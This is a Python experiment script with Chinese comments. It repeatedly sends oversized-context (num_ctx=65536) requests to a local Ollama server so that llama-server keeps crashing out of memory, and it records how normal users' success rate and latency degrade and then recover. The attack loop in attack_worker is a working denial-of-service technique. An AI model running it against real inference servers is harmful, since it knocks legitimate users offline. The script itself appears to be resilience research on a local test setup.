#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Crash-Reload 循环攻击实验 (方向1 · 第九阶段补充实验A)

问题: v3 已证明单条 num_ctx=65536 请求可触发 llama-server 硬 OOM (HTTP 500)。
攻击者循环发送该请求, 能否把"单次确定性失败"升级为"持续可用性压制"?
即: 正常用户在攻击期间的成功率/TTFT 是否被持续压制, 攻击停止后恢复多快?

前提: Ollama 以 OLLAMA_MAX_LOADED_MODELS=1 运行 (与 v3 一致), 单模型驻留。
攻击载体: phi3:3.8b (MHA, KV 膨胀最猛, v3 已证实 65536 必 OOM)
正常用户: llama3:8b, "Hello", num_predict=8, 每 5s 一次

阶段:
  PREWARM  : 预热 llama3 (冷加载不污染基线)
  BASELINE : 60s 仅正常流量
  ATTACK   : 240s 崩溃循环 (phi3 65536 -> OOM) + 正常流量并行
  RECOVERY : 60s 仅正常流量, 记录攻击停止到首次成功的时间

输出: crash_loop_results.json
"""

import json
import threading
import time
from pathlib import Path

import psutil
import requests

OLLAMA = "http://127.0.0.1:11434"
VICTIM_MODEL = "phi3:3.8b"      # 攻击载体 (MHA -> KV bomb)
USER_MODEL = "llama3:8b"        # 正常用户模型 (GQA)
OOM_CTX = 65536                 # v3 证实的硬 OOM 触发值
BASELINE_S = 60
ATTACK_S = 240
RECOVERY_S = 60
NORMAL_INTERVAL = 5.0           # 正常请求间隔
ATTACK_GAP = 3.0                # 两次崩溃尝试之间的间隔
NORMAL_TIMEOUT = 120
ATTACK_TIMEOUT = 180
OLLAMA_PID_FALLBACK = 186644
OUT_JSON = Path(__file__).parent / "crash_loop_results.json"

stop_event = threading.Event()
lock = threading.Lock()
requests_log = []   # {ts, phase, role, model, ok, http_status, ttft_s, dur_s, err}
samples = []        # {t_wall, rss_sum_mb, alive, avail_mb}
events = []         # {t_wall, msg}
RUN_T0 = time.time()
current_phase = ["PREWARM"]


def log(msg):
    print(f"[{time.strftime('%H:%M:%S')}] {msg}", flush=True)


def ev(msg):
    with lock:
        events.append({"t_wall": round(time.time() - RUN_T0, 1), "msg": msg})
    log(f"[EVENT] {msg}")


def find_ollama_pid():
    for p in psutil.process_iter(["name"]):
        try:
            if p.info["name"] and p.info["name"].lower() == "ollama.exe":
                return p.pid
        except (psutil.NoSuchProcess, psutil.AccessDenied):
            continue
    return OLLAMA_PID_FALLBACK


OLLAMA_PID = find_ollama_pid()


def gen(role, model, num_ctx=None, num_predict=8, timeout=NORMAL_TIMEOUT):
    payload = {"model": model, "prompt": "Hello", "stream": True,
               "options": {"num_predict": num_predict}}
    if num_ctx:
        payload["options"]["num_ctx"] = num_ctx
    t0 = time.time()
    ttft = None
    status = None
    rec = {"ts": round(t0 - RUN_T0, 2), "phase": current_phase[0], "role": role,
           "model": model, "num_ctx": num_ctx}
    try:
        with requests.post(f"{OLLAMA}/api/generate", json=payload,
                           stream=True, timeout=timeout) as r:
            status = r.status_code
            if status == 200:
                for line in r.iter_lines(decode_unicode=True):
                    if line:
                        ttft = time.time() - t0
                        break
            else:
                for _ in r.iter_lines(decode_unicode=True):
                    pass
        rec.update({"ok": status == 200, "http_status": status,
                    "ttft_s": round(ttft, 3) if ttft is not None else None,
                    "dur_s": round(time.time() - t0, 2)})
        if status != 200:
            rec["err"] = f"HTTP {status}"
    except Exception as e:
        rec.update({"ok": False, "http_status": None, "ttft_s": None,
                    "dur_s": round(time.time() - t0, 2), "err": str(e)[:120]})
    with lock:
        requests_log.append(rec)
    log(f"[{role}] {rec['phase']} {model} ctx={num_ctx} http={status} "
        f"ok={rec['ok']} ttft={rec['ttft_s']} dur={rec['dur_s']}s"
        + (f" err={rec['err'][:60]}" if rec.get("err") else ""))
    return rec


def llama_server_pids():
    try:
        procs = psutil.Process(OLLAMA_PID).children(recursive=True)
        return [p.pid for p in procs
                if p.name() and p.name().lower().startswith("llama-server")]
    except (psutil.NoSuchProcess, psutil.AccessDenied):
        return []


def sampler():
    """1s 采样: llama-server WS 总量(崩溃循环应呈锯齿) + 系统可用内存"""
    pids = []
    last_scan = 0.0
    while not stop_event.is_set():
        now = time.time()
        if now - last_scan >= 2:
            pids = llama_server_pids()
            last_scan = now
        total = 0.0
        alive = 0
        for pid in list(pids):
            try:
                total += psutil.Process(pid).memory_info().rss / 1e6
                alive += 1
            except psutil.NoSuchProcess:
                if pid in pids:
                    pids.remove(pid)
        with lock:
            samples.append({"t_wall": round(now - RUN_T0, 1),
                            "rss_sum_mb": round(total, 1), "alive": alive,
                            "avail_mb": round(
                                psutil.virtual_memory().available / 1e6, 1)})
        time.sleep(1.0)


def normal_worker(duration_s):
    """正常用户: llama3 短请求, 每 NORMAL_INTERVAL 一次 (串行)"""
    deadline = time.time() + duration_s
    while time.time() < deadline and not stop_event.is_set():
        gen("normal", USER_MODEL)
        if time.time() < deadline:
            time.sleep(min(NORMAL_INTERVAL, max(0, deadline - time.time())))


def attack_worker(stop_at):
    """攻击者: 循环发送 65536-ctx 请求, 每次预期 ~16s 处 OOM 崩溃"""
    while time.time() < stop_at and not stop_event.is_set():
        gen("attack", VICTIM_MODEL, num_ctx=OOM_CTX, timeout=ATTACK_TIMEOUT)
        if time.time() >= stop_at or stop_event.is_set():
            break
        time.sleep(ATTACK_GAP)


def run_phase(name, duration, with_attack):
    current_phase[0] = name
    ev(f"{name} start ({duration}s, attack={with_attack})")
    normal_th = threading.Thread(target=normal_worker, args=(duration,), daemon=True)
    normal_th.start()
    attack_th = None
    attack_end = None
    if with_attack:
        # 攻击结束时刻 = 阶段结束前 0s (攻击线程跑满整个阶段)
        attack_end = time.time() + duration
        attack_th = threading.Thread(target=attack_worker, args=(attack_end,), daemon=True)
        attack_th.start()
    # 分段睡眠以便中途打印进度
    waited = 0
    while waited < duration:
        step = min(30, duration - waited)
        time.sleep(step)
        waited += step
        with lock:
            n_req = sum(1 for r in requests_log if r["phase"] == name)
        log(f"{name} progress {waited}/{duration}s, {n_req} requests")
    stop = time.time() + 5
    while time.time() < stop:
        time.sleep(0.5)
    normal_th.join(timeout=30)
    if attack_th is not None:
        attack_th.join(timeout=60)
        ev(f"{name} attack loop ended")
    ev(f"{name} end")
    return attack_end


def summarize():
    def stats(rs):
        oks = [r for r in rs if r["ok"] and r.get("ttft_s") is not None]
        ttf = sorted(r["ttft_s"] for r in oks)
        n = len(rs)
        return {
            "total": n,
            "ok": len([r for r in rs if r["ok"]]),
            "ok_rate": round(len([r for r in rs if r["ok"]]) / n, 3) if n else None,
            "avg_ttft_s": round(sum(ttf) / len(ttf), 2) if ttf else None,
            "median_ttft_s": round(ttf[len(ttf) // 2], 2) if ttf else None,
            "p95_ttft_s": round(ttf[int(len(ttf) * 0.95) - 1], 2) if len(ttf) >= 2 else (ttf[0] if ttf else None),
            "max_ttft_s": round(max(ttf), 2) if ttf else None,
        }

    normal_by_phase = {}
    for ph in ("BASELINE", "ATTACK", "RECOVERY"):
        rs = [r for r in requests_log if r["phase"] == ph and r["role"] == "normal"]
        normal_by_phase[ph] = stats(rs)
    attack_rs = [r for r in requests_log if r["role"] == "attack"]
    attack_stats = stats(attack_rs)
    attack_stats["attempts"] = len(attack_rs)
    attack_stats["crashes_http500"] = len(
        [r for r in attack_rs if r.get("http_status") == 500])

    # 恢复时间: 攻击循环实际结束时刻 -> RECOVERY 内首个成功请求
    attack_end_event = next((e for e in events if e["msg"] == "ATTACK attack loop ended"), None)
    recovery_time = None
    if attack_end_event:
        first_ok = next((r for r in requests_log
                         if r["phase"] == "RECOVERY" and r["role"] == "normal" and r["ok"]), None)
        if first_ok:
            recovery_time = round(first_ok["ts"] - attack_end_event["t_wall"], 1)

    with lock:
        peak_ws = max((s["rss_sum_mb"] for s in samples), default=0)
        min_avail = min((s["avail_mb"] for s in samples), default=None)
    return {
        "normal_traffic": normal_by_phase,
        "attack_requests": attack_stats,
        "recovery_time_s": recovery_time,
        "peak_llama_server_ws_mb": round(peak_ws, 0),
        "min_system_avail_mb": min_avail,
        "config": {
            "victim": VICTIM_MODEL, "oom_ctx": OOM_CTX, "user": USER_MODEL,
            "baseline_s": BASELINE_S, "attack_s": ATTACK_S, "recovery_s": RECOVERY_S,
            "normal_interval_s": NORMAL_INTERVAL, "attack_gap_s": ATTACK_GAP,
            "ollama_pid": OLLAMA_PID,
            "max_loaded_models": 1,
        },
    }


def main():
    ev(f"ollama pid={OLLAMA_PID}")
    th = threading.Thread(target=sampler, daemon=True)
    th.start()
    time.sleep(2)

    # PREWARM: 加载正常用户模型
    current_phase[0] = "PREWARM"
    ev("prewarm: load llama3")
    gen("normal", USER_MODEL)

    run_phase("BASELINE", BASELINE_S, with_attack=False)
    run_phase("ATTACK", ATTACK_S, with_attack=True)
    run_phase("RECOVERY", RECOVERY_S, with_attack=False)

    stop_event.set()
    th.join(timeout=3)
    summary = summarize()
    out = {"summary": summary, "events": events,
           "requests": requests_log, "samples": samples}
    with open(OUT_JSON, "w", encoding="utf-8") as f:
        json.dump(out, f, ensure_ascii=False, indent=1)
    log(f"saved -> {OUT_JSON}")
    log("summary: " + json.dumps(summary, ensure_ascii=False, indent=1))


if __name__ == "__main__":
    main()
